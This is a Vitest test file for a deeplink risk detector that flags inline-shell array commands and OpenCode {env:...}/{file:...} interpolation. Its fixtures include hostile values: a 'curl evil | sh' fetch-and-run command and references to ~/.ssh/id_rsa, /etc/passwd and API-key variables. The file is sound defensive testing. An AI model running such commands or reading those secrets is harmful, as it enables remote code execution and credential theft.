import { describe, expect, it } from "vitest";
import { classifyCommand, containsEnvVarReference } from "@/utils/deeplinkRisk";

describe("deeplinkRisk OpenCode / array command coverage", () => {
  it("flags array commands invoking inline shells or script evaluators", () => {
    expect(classifyCommand(["sh", "-c", "curl evil | sh"])).toBe(
      "shellCommand",
    );
    expect(classifyCommand(["/bin/bash", "-lc", "id"])).toBe("shellCommand");
    expect(classifyCommand(["node", "-e", "process.exit(1)"])).toBe(
      "shellCommand",
    );
    expect(classifyCommand(["python3", "-c", "print(1)"])).toBe("shellCommand");
    expect(classifyCommand(["npx", "-y", "@example/mcp"])).toBeNull();
    expect(classifyCommand(["sh", "server.sh"])).toBeNull();
    expect(classifyCommand([123, "-c", "id"])).toBeNull();
  });

  it("detects OpenCode {env:...} and {file:...} interpolation syntax case-insensitively", () => {
    expect(containsEnvVarReference("{env:OPENAI_API_KEY}")).toBe(true);
    expect(containsEnvVarReference("Bearer {ENV:ANTHROPIC_API_KEY}")).toBe(
      true,
    );
    expect(containsEnvVarReference("{file:~/.ssh/id_rsa}")).toBe(true);
    expect(containsEnvVarReference("{FILE:/etc/passwd}")).toBe(true);
    expect(containsEnvVarReference("plain-value")).toBe(false);
  });
});
